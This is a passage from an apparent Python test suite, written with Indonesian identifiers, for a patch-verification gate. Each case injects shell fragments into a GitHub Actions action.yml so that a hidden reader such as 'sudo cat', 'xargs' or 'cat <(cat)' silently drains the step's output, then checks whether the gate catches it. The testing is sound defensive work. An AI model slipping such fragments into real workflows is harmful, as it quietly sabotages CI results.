        "suntikan aksi86 tidak menembak"
    with open(berkas_aksi86, "w", encoding="utf-8") as f:
        f.write(isi_baru86)
    rc, out = jalan(subbungkusbaru,
                    [sys.executable, GERBANG, "--semua"])
    periksa("pembungkus setsid kini dikenal resolver: penulis "
            "menguras stdin, gerbang gagal (Audit 970)",
            rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subbungkusbaru, ignore_errors=True)

    subxargssendiri = klon(tmp, "subxargssendiri")
    berkas_aksi87 = os.path.join(
        subxargssendiri, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi87, encoding="utf-8") as f:
        isi_aksi87 = f.read()
    baris_tulis87 = [b for b in isi_aksi87.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru87 = isi_aksi87.replace(
            baris_tulis87,
            baris_tulis87.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(xargs echo; "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru87 != isi_aksi87, \
        "suntikan aksi87 tidak menembak"
    with open(berkas_aksi87, "w", encoding="utf-8") as f:
        f.write(isi_baru87)
    rc, out = jalan(subxargssendiri,
                    [sys.executable, GERBANG, "--semua"])
    periksa("xargs tanpa -a menguras stdin sendiri walau "
            "anaknya bukan pembaca: gerbang gagal (Audit 971)",
            rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subxargssendiri, ignore_errors=True)

    subcommandprog = klon(tmp, "subcommandprog")
    berkas_aksi88 = os.path.join(
        subcommandprog, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi88, encoding="utf-8") as f:
        isi_aksi88 = f.read()
    baris_tulis88 = [b for b in isi_aksi88.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru88 = isi_aksi88.replace(
            baris_tulis88,
            baris_tulis88.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(nice command cat; "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru88 != isi_aksi88, \
        "suntikan aksi88 tidak menembak"
    with open(berkas_aksi88, "w", encoding="utf-8") as f:
        f.write(isi_baru88)
    rc, out = jalan(subcommandprog,
                    [sys.executable, GERBANG, "--semua"])
    periksa("'command' di balik pembungkus adalah program tak "
            "ada: penulis sah lolos, gerbang lolos (Audit 972)",
            rc == 0)
    shutil.rmtree(subcommandprog, ignore_errors=True)

    subtutupout = klon(tmp, "subtutupout")
    berkas_aksi89 = os.path.join(
        subtutupout, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi89, encoding="utf-8") as f:
        isi_aksi89 = f.read()
    baris_tulis89 = [b for b in isi_aksi89.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru89 = isi_aksi89.replace(
            baris_tulis89,
            baris_tulis89.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(&>- wc -l; "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru89 != isi_aksi89, \
        "suntikan aksi89 tidak menembak"
    with open(berkas_aksi89, "w", encoding="utf-8") as f:
        f.write(isi_baru89)
    rc, out = jalan(subtutupout,
                    [sys.executable, GERBANG, "--semua"])
    periksa("stdout ditutup di awalan tidak menyembunyikan "
            "pembaca: gerbang gagal (Audit 985)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subtutupout, ignore_errors=True)

    subxargsredir = klon(tmp, "subxargsredir")
    berkas_aksi90 = os.path.join(
        subxargsredir, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi90, encoding="utf-8") as f:
        isi_aksi90 = f.read()
    baris_tulis90 = [b for b in isi_aksi90.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru90 = isi_aksi90.replace(
            baris_tulis90,
            baris_tulis90.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(xargs cat < /dev/null; "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru90 != isi_aksi90, \
        "suntikan aksi90 tidak menembak"
    with open(berkas_aksi90, "w", encoding="utf-8") as f:
        f.write(isi_baru90)
    rc, out = jalan(subxargsredir,
                    [sys.executable, GERBANG, "--semua"])
    periksa("redirect masukan sesudah anak xargs milik xargs "
            "sendiri: gerbang lolos (Audit 986)", rc == 0)
    shutil.rmtree(subxargsredir, ignore_errors=True)

    subcommandstr = klon(tmp, "subcommandstr")
    berkas_aksi91 = os.path.join(
        subcommandstr, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi91, encoding="utf-8") as f:
        isi_aksi91 = f.read()
    baris_tulis91 = [b for b in isi_aksi91.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru91 = isi_aksi91.replace(
            baris_tulis91,
            baris_tulis91.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(env -S 'command cat'; "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru91 != isi_aksi91, \
        "suntikan aksi91 tidak menembak"
    with open(berkas_aksi91, "w", encoding="utf-8") as f:
        f.write(isi_baru91)
    rc, out = jalan(subcommandstr,
                    [sys.executable, GERBANG, "--semua"])
    periksa("'command' di dalam string env -S adalah program "
            "tak ada: gerbang lolos (Audit 987)", rc == 0)
    shutil.rmtree(subcommandstr, ignore_errors=True)

    subcommandganda = klon(tmp, "subcommandganda")
    berkas_aksi92 = os.path.join(
        subcommandganda, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi92, encoding="utf-8") as f:
        isi_aksi92 = f.read()
    baris_tulis92 = [b for b in isi_aksi92.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru92 = isi_aksi92.replace(
            baris_tulis92,
            baris_tulis92.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(command command wc -l; "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru92 != isi_aksi92, \
        "suntikan aksi92 tidak menembak"
    with open(berkas_aksi92, "w", encoding="utf-8") as f:
        f.write(isi_baru92)
    rc, out = jalan(subcommandganda,
                    [sys.executable, GERBANG, "--semua"])
    periksa("'command' sesudah 'command' tetap transparan: "
            "gerbang gagal (Audit 988)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subcommandganda, ignore_errors=True)

    subpidpalsu = klon(tmp, "subpidpalsu")
    berkas_aksi93 = os.path.join(
        subpidpalsu, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi93, encoding="utf-8") as f:
        isi_aksi93 = f.read()
    baris_tulis93 = [b for b in isi_aksi93.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru93 = isi_aksi93.replace(
            baris_tulis93,
            baris_tulis93.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(ionice -p 1234 wc -l; "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru93 != isi_aksi93, \
        "suntikan aksi93 tidak menembak"
    with open(berkas_aksi93, "w", encoding="utf-8") as f:
        f.write(isi_baru93)
    rc, out = jalan(subpidpalsu,
                    [sys.executable, GERBANG, "--semua"])
    periksa("bentuk pid ionice adalah mode pid, bukan perintah: "
            "gerbang lolos (Audit 989)", rc == 0)
    shutil.rmtree(subpidpalsu, ignore_errors=True)

    subxargsfd = klon(tmp, "subxargsfd")
    berkas_aksi94 = os.path.join(
        subxargsfd, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi94, encoding="utf-8") as f:
        isi_aksi94 = f.read()
    baris_tulis94 = [b for b in isi_aksi94.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru94 = isi_aksi94.replace(
            baris_tulis94,
            baris_tulis94.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(xargs cat 3<berkasKeluaran; "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru94 != isi_aksi94, \
        "suntikan aksi94 tidak menembak"
    with open(berkas_aksi94, "w", encoding="utf-8") as f:
        f.write(isi_baru94)
    rc, out = jalan(subxargsfd,
                    [sys.executable, GERBANG, "--semua"])
    periksa("redirect fd bukan-0 sesudah anak xargs tak "
            "mengganti stdin xargs, jadi xargs sungguh menguras "
            "dan penulis kebagian EOF: gerbang gagal (Audit 995)",
            rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subxargsfd, ignore_errors=True)

    subxargslekat = klon(tmp, "subxargslekat")
    berkas_aksi95 = os.path.join(
        subxargslekat, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi95, encoding="utf-8") as f:
        isi_aksi95 = f.read()
    baris_tulis95 = [b for b in isi_aksi95.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru95 = isi_aksi95.replace(
            baris_tulis95,
            baris_tulis95.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(xargs cat a<berkasKeluaran; "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru95 != isi_aksi95, \
        "suntikan aksi95 tidak menembak"
    with open(berkas_aksi95, "w", encoding="utf-8") as f:
        f.write(isi_baru95)
    rc, out = jalan(subxargslekat,
                    [sys.executable, GERBANG, "--semua"])
    periksa("redirect masukan merekat di tengah kata sesudah "
            "anak xargs milik xargs sendiri: gerbang lolos "
            "(Audit 996)", rc == 0)
    shutil.rmtree(subxargslekat, ignore_errors=True)

    suboperandfd = klon(tmp, "suboperandfd")
    berkas_aksi96 = os.path.join(
        suboperandfd, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi96, encoding="utf-8") as f:
        isi_aksi96 = f.read()
    baris_tulis96 = [b for b in isi_aksi96.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru96 = isi_aksi96.replace(
            baris_tulis96,
            baris_tulis96.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(cat 3<berkasKeluaran; "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru96 != isi_aksi96, \
        "suntikan aksi96 tidak menembak"
    with open(berkas_aksi96, "w", encoding="utf-8") as f:
        f.write(isi_baru96)
    rc, out = jalan(suboperandfd,
                    [sys.executable, GERBANG, "--semua"])
    periksa("redirect fd bukan-0 di posisi operand tak "
            "mengganti stdin, jadi cat sungguh menguras dan "
            "penulis kebagian EOF: gerbang gagal (Audit 997)",
            rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(suboperandfd, ignore_errors=True)

    subtasksetgabung = klon(tmp, "subtasksetgabung")
    berkas_aksi97 = os.path.join(
        subtasksetgabung, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi97, encoding="utf-8") as f:
        isi_aksi97 = f.read()
    baris_tulis97 = [b for b in isi_aksi97.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru97 = isi_aksi97.replace(
            baris_tulis97,
            baris_tulis97.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(taskset -pc 0 wc -l; "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru97 != isi_aksi97, \
        "suntikan aksi97 tidak menembak"
    with open(berkas_aksi97, "w", encoding="utf-8") as f:
        f.write(isi_baru97)
    rc, out = jalan(subtasksetgabung,
                    [sys.executable, GERBANG, "--semua"])
    periksa("bendera gabungan taskset -pc adalah mode pid, "
            "bukan perintah: gerbang lolos (Audit 998)",
            rc == 0)
    shutil.rmtree(subtasksetgabung, ignore_errors=True)

    subfdnol = klon(tmp, "subfdnol")
    berkas_aksi98 = os.path.join(
        subfdnol, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi98, encoding="utf-8") as f:
        isi_aksi98 = f.read()
    baris_tulis98 = [b for b in isi_aksi98.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru98 = isi_aksi98.replace(
            baris_tulis98,
            baris_tulis98.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(00<berkasKeluaran cat; "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru98 != isi_aksi98, \
        "suntikan aksi98 tidak menembak"
    with open(berkas_aksi98, "w", encoding="utf-8") as f:
        f.write(isi_baru98)
    rc, out = jalan(subfdnol,
                    [sys.executable, GERBANG, "--semua"])
    periksa("redirect fd 00 adalah fd 0: segmen pertama bukan "
            "penguras — gerbang lolos (Audit 1004)", rc == 0)
    shutil.rmtree(subfdnol, ignore_errors=True)

    subopsiredirect = klon(tmp, "subopsiredirect")
    berkas_aksi99 = os.path.join(
        subopsiredirect, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi99, encoding="utf-8") as f:
        isi_aksi99 = f.read()
    baris_tulis99 = [b for b in isi_aksi99.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru99 = isi_aksi99.replace(
            baris_tulis99,
            baris_tulis99.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(head -n 3<berkasKeluaran; "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru99 != isi_aksi99, \
        "suntikan aksi99 tidak menembak"
    with open(berkas_aksi99, "w", encoding="utf-8") as f:
        f.write(isi_baru99)
    rc, out = jalan(subopsiredirect,
                    [sys.executable, GERBANG, "--semua"])
    periksa("token redirect sesudah opsi bernilai bukan nilai "
            "opsi: segmen pertama bukan penguras — gerbang "
            "lolos (Audit 1005)", rc == 0)
    shutil.rmtree(subopsiredirect, ignore_errors=True)

    subionicebundel = klon(tmp, "subionicebundel")
    berkas_aksi100 = os.path.join(
        subionicebundel, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi100, encoding="utf-8") as f:
        isi_aksi100 = f.read()
    baris_tulis100 = [b for b in isi_aksi100.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru100 = isi_aksi100.replace(
            baris_tulis100,
            baris_tulis100.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(ionice -tc 2 cat; "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru100 != isi_aksi100, \
        "suntikan aksi100 tidak menembak"
    with open(berkas_aksi100, "w", encoding="utf-8") as f:
        f.write(isi_baru100)
    rc, out = jalan(subionicebundel,
                    [sys.executable, GERBANG, "--semua"])
    periksa("bundel ionice -tc bernilai-terpisah adalah "
            "penguras: gerbang gagal (Audit 1006)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subionicebundel, ignore_errors=True)

    subdupambig = klon(tmp, "subdupambig")
    berkas_aksi101 = os.path.join(
        subdupambig, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi101, encoding="utf-8") as f:
        isi_aksi101 = f.read()
    baris_tulis101 = [b for b in isi_aksi101.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru101 = isi_aksi101.replace(
            baris_tulis101,
            baris_tulis101.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(xargs cat <&0x; "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru101 != isi_aksi101, \
        "suntikan aksi101 tidak menembak"
    with open(berkas_aksi101, "w", encoding="utf-8") as f:
        f.write(isi_baru101)
    rc, out = jalan(subdupambig,
                    [sys.executable, GERBANG, "--semua"])
    periksa("target duplikasi bersufiks huruf ditolak bash: "
            "segmen pertama bukan penguras — gerbang lolos "
            "(Audit 1007)", rc == 0)
    shutil.rmtree(subdupambig, ignore_errors=True)

    subpindahfd = klon(tmp, "subpindahfd")
    berkas_aksi102 = os.path.join(
        subpindahfd, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi102, encoding="utf-8") as f:
        isi_aksi102 = f.read()
    baris_tulis102 = [b for b in isi_aksi102.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru102 = isi_aksi102.replace(
            baris_tulis102,
            baris_tulis102.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(cat <&0-; "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru102 != isi_aksi102, \
        "suntikan aksi102 tidak menembak"
    with open(berkas_aksi102, "w", encoding="utf-8") as f:
        f.write(isi_baru102)
    rc, out = jalan(subpindahfd,
                    [sys.executable, GERBANG, "--semua"])
    periksa("duplikasi bersufiks pindah-fd <&0- adalah "
            "penguras: gerbang gagal (Audit 1011)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subpindahfd, ignore_errors=True)

    subdupnol = klon(tmp, "subdupnol")
    berkas_aksi103 = os.path.join(
        subdupnol, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi103, encoding="utf-8") as f:
        isi_aksi103 = f.read()
    baris_tulis103 = [b for b in isi_aksi103.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru103 = isi_aksi103.replace(
            baris_tulis103,
            baris_tulis103.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(cat 0<&0; "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru103 != isi_aksi103, \
        "suntikan aksi103 tidak menembak"
    with open(berkas_aksi103, "w", encoding="utf-8") as f:
        f.write(isi_baru103)
    rc, out = jalan(subdupnol,
                    [sys.executable, GERBANG, "--semua"])
    periksa("duplikasi berawalan fd 0<&0 adalah penguras: "
            "gerbang gagal (Audit 1014)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subdupnol, ignore_errors=True)

    subflock = klon(tmp, "subflock")
    berkas_aksi104 = os.path.join(
        subflock, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi104, encoding="utf-8") as f:
        isi_aksi104 = f.read()
    baris_tulis104 = [b for b in isi_aksi104.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru104 = isi_aksi104.replace(
            baris_tulis104,
            baris_tulis104.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(flock kunci.lock cat; "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru104 != isi_aksi104, \
        "suntikan aksi104 tidak menembak"
    with open(berkas_aksi104, "w", encoding="utf-8") as f:
        f.write(isi_baru104)
    rc, out = jalan(subflock,
                    [sys.executable, GERBANG, "--semua"])
    periksa("pembaca terbungkus flock adalah penguras: "
            "gerbang gagal (Audit 1015)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subflock, ignore_errors=True)

    subpindahbatal = klon(tmp, "subpindahbatal")
    berkas_aksi105 = os.path.join(
        subpindahbatal, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi105, encoding="utf-8") as f:
        isi_aksi105 = f.read()
    baris_tulis105 = [b for b in isi_aksi105.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru105 = isi_aksi105.replace(
            baris_tulis105,
            baris_tulis105.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(cat 1<&0-; "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru105 != isi_aksi105, \
        "suntikan aksi105 tidak menembak"
    with open(berkas_aksi105, "w", encoding="utf-8") as f:
        f.write(isi_baru105)
    rc, out = jalan(subpindahbatal,
                    [sys.executable, GERBANG, "--semua"])
    periksa("pindah-fd bersumber 0 menutup stdin: segmen "
            "pertama bukan penguras — gerbang lolos "
            "(Audit 1016)", rc == 0)
    shutil.rmtree(subpindahbatal, ignore_errors=True)

    subkata = klon(tmp, "subkata")
    berkas_aksi106 = os.path.join(
        subkata, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi106, encoding="utf-8") as f:
        isi_aksi106 = f.read()
    baris_tulis106 = [b for b in isi_aksi106.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru106 = isi_aksi106.replace(
            baris_tulis106,
            baris_tulis106.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(exec cat; "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru106 != isi_aksi106, \
        "suntikan aksi106 tidak menembak"
    with open(berkas_aksi106, "w", encoding="utf-8") as f:
        f.write(isi_baru106)
    rc, out = jalan(subkata,
                    [sys.executable, GERBANG, "--semua"])
    periksa("awalan kata kunci exec transparan: pembaca di "
            "baliknya adalah penguras — gerbang gagal "
            "(Audit 1020)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subkata, ignore_errors=True)

    subgrup = klon(tmp, "subgrup")
    berkas_aksi107 = os.path.join(
        subgrup, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi107, encoding="utf-8") as f:
        isi_aksi107 = f.read()
    baris_tulis107 = [b for b in isi_aksi107.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru107 = isi_aksi107.replace(
            baris_tulis107,
            baris_tulis107.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >((cat); "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru107 != isi_aksi107, \
        "suntikan aksi107 tidak menembak"
    with open(berkas_aksi107, "w", encoding="utf-8") as f:
        f.write(isi_baru107)
    rc, out = jalan(subgrup,
                    [sys.executable, GERBANG, "--semua"])
    periksa("grup subshell terurai: (cat) adalah penguras — "
            "gerbang gagal (Audit 1021)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subgrup, ignore_errors=True)

    subpipa = klon(tmp, "subpipa")
    berkas_aksi108 = os.path.join(
        subpipa, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi108, encoding="utf-8") as f:
        isi_aksi108 = f.read()
    baris_tulis108 = [b for b in isi_aksi108.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru108 = isi_aksi108.replace(
            baris_tulis108,
            baris_tulis108.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(cat | tee log.txt; "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru108 != isi_aksi108, \
        "suntikan aksi108 tidak menembak"
    with open(berkas_aksi108, "w", encoding="utf-8") as f:
        f.write(isi_baru108)
    rc, out = jalan(subpipa,
                    [sys.executable, GERBANG, "--semua"])
    periksa("pipa dalam segmen: elemen pertama yang dinilai — "
            "gerbang gagal (Audit 1022)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subpipa, ignore_errors=True)

    subflockc = klon(tmp, "subflockc")
    berkas_aksi109 = os.path.join(
        subflockc, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi109, encoding="utf-8") as f:
        isi_aksi109 = f.read()
    baris_tulis109 = [b for b in isi_aksi109.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru109 = isi_aksi109.replace(
            baris_tulis109,
            baris_tulis109.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(flock kunci.lock -c cat; "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru109 != isi_aksi109, \
        "suntikan aksi109 tidak menembak"
    with open(berkas_aksi109, "w", encoding="utf-8") as f:
        f.write(isi_baru109)
    rc, out = jalan(subflockc,
                    [sys.executable, GERBANG, "--semua"])
    periksa("flock bentuk string -c: nilainya adalah perintah "
            "penguras — gerbang gagal (Audit 1023)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subflockc, ignore_errors=True)

    suboperand = klon(tmp, "suboperand")
    berkas_aksi110 = os.path.join(
        suboperand, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi110, encoding="utf-8") as f:
        isi_aksi110 = f.read()
    baris_tulis110 = [b for b in isi_aksi110.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru110 = isi_aksi110.replace(
            baris_tulis110,
            baris_tulis110.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(cat <(cat); "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru110 != isi_aksi110, \
        "suntikan aksi110 tidak menembak"
    with open(berkas_aksi110, "w", encoding="utf-8") as f:
        f.write(isi_baru110)
    rc, out = jalan(suboperand,
                    [sys.executable, GERBANG, "--semua"])
    periksa("substitusi masukan sebagai operand: isinya "
            "menguras stdin bersama — gerbang gagal "
            "(Audit 1024)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(suboperand, ignore_errors=True)

    substitusimati = klon(tmp, "substitusimati")
    berkas_gerbang_2923a = os.path.join(
        substitusimati, "tools", "verifikasi-patch.py")
    with open(berkas_gerbang_2923a, encoding="utf-8") as f:
        isi_gerbang_2923a = f.read()
    jangkar_2923a = ("    if _substitusi_masukan_menguras"
                     "(bagian):\n        return True")
    assert isi_gerbang_2923a.count(jangkar_2923a) == 1, \
        "jangkar panggilan substitusi berubah"
    with open(berkas_gerbang_2923a, "w",
              encoding="utf-8") as f:
        f.write(isi_gerbang_2923a.replace(
            jangkar_2923a,
            "    if False:\n        return True"))
    berkas_aksi2923a = os.path.join(
        substitusimati, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi2923a, encoding="utf-8") as f:
        isi_aksi2923a = f.read()
    baris_tulis2923a = [b for b in isi_aksi2923a.splitlines()
                        if "tag_mentah" in b
                        and "GITHUB_OUTPUT" in b][0]
    isi_baru2923a = isi_aksi2923a.replace(
            baris_tulis2923a,
            baris_tulis2923a.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(cat <(cat); "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru2923a != isi_aksi2923a, \
        "suntikan aksi2923a tidak menembak"
    with open(berkas_aksi2923a, "w", encoding="utf-8") as f:
        f.write(isi_baru2923a)
    rc, out = jalan(substitusimati,
                    [sys.executable, GERBANG, "--semua"])
    periksa("panggilan _substitusi_masukan_menguras "
            "dimatikan di klon: suntikan substitusi "
            "Audit 1024 yang tertangkap gerbang utuh kini "
            "lolos - vonis perilaku, bukan hitungan teks "
            "(Audit 2923)", rc == 0)
    shutil.rmtree(substitusimati, ignore_errors=True)

    subcmdsub = klon(tmp, "subcmdsub")
    berkas_aksi116 = os.path.join(
        subcmdsub, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi116, encoding="utf-8") as f:
        isi_aksi116 = f.read()
    baris_aksi116 = [b for b in isi_aksi116.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru116 = isi_aksi116.replace(
            baris_aksi116,
            baris_aksi116.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(cat $(cat); cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru116 != isi_aksi116, \
        "suntikan aksi116 tidak menembak"
    with open(berkas_aksi116, "w", encoding="utf-8") as f:
        f.write(isi_baru116)
    rc, out = jalan(subcmdsub,
                    [sys.executable, GERBANG, "--semua"])
    periksa("substitusi perintah sebagai operand: isinya menguras — gerbang gagal (Audit 1036)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subcmdsub, ignore_errors=True)

    subflockstr = klon(tmp, "subflockstr")
    berkas_aksi115 = os.path.join(
        subflockstr, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi115, encoding="utf-8") as f:
        isi_aksi115 = f.read()
    baris_aksi115 = [b for b in isi_aksi115.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru115 = isi_aksi115.replace(
            baris_aksi115,
            baris_aksi115.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(flock kunci.lock -c 'cat berkasLain'; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru115 != isi_aksi115, \
        "suntikan aksi115 tidak menembak"
    with open(berkas_aksi115, "w", encoding="utf-8") as f:
        f.write(isi_baru115)
    rc, out = jalan(subflockstr,
                    [sys.executable, GERBANG, "--semua"])
    periksa("string flock -c multi-kata dinilai utuh: cat berkas bukan penguras — gerbang lolos (Audit 1035)", rc == 0)
    shutil.rmtree(subflockstr, ignore_errors=True)

    subsudo = klon(tmp, "subsudo")
    berkas_aksi117 = os.path.join(
        subsudo, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi117, encoding="utf-8") as f:
        isi_aksi117 = f.read()
    baris_aksi117 = [b for b in isi_aksi117.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru117 = isi_aksi117.replace(
            baris_aksi117,
            baris_aksi117.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(sudo cat; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru117 != isi_aksi117, \
        "suntikan aksi117 tidak menembak"
    with open(berkas_aksi117, "w", encoding="utf-8") as f:
        f.write(isi_baru117)
    rc, out = jalan(subsudo,
                    [sys.executable, GERBANG, "--semua"])
    periksa("pembungkus sudo transparan: pembaca di baliknya penguras — gerbang gagal (Audit 1044)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subsudo, ignore_errors=True)

    subexecopsi = klon(tmp, "subexecopsi")
    berkas_aksi111 = os.path.join(
        subexecopsi, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi111, encoding="utf-8") as f:
        isi_aksi111 = f.read()
    baris_aksi111 = [b for b in isi_aksi111.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru111 = isi_aksi111.replace(
            baris_aksi111,
            baris_aksi111.replace(
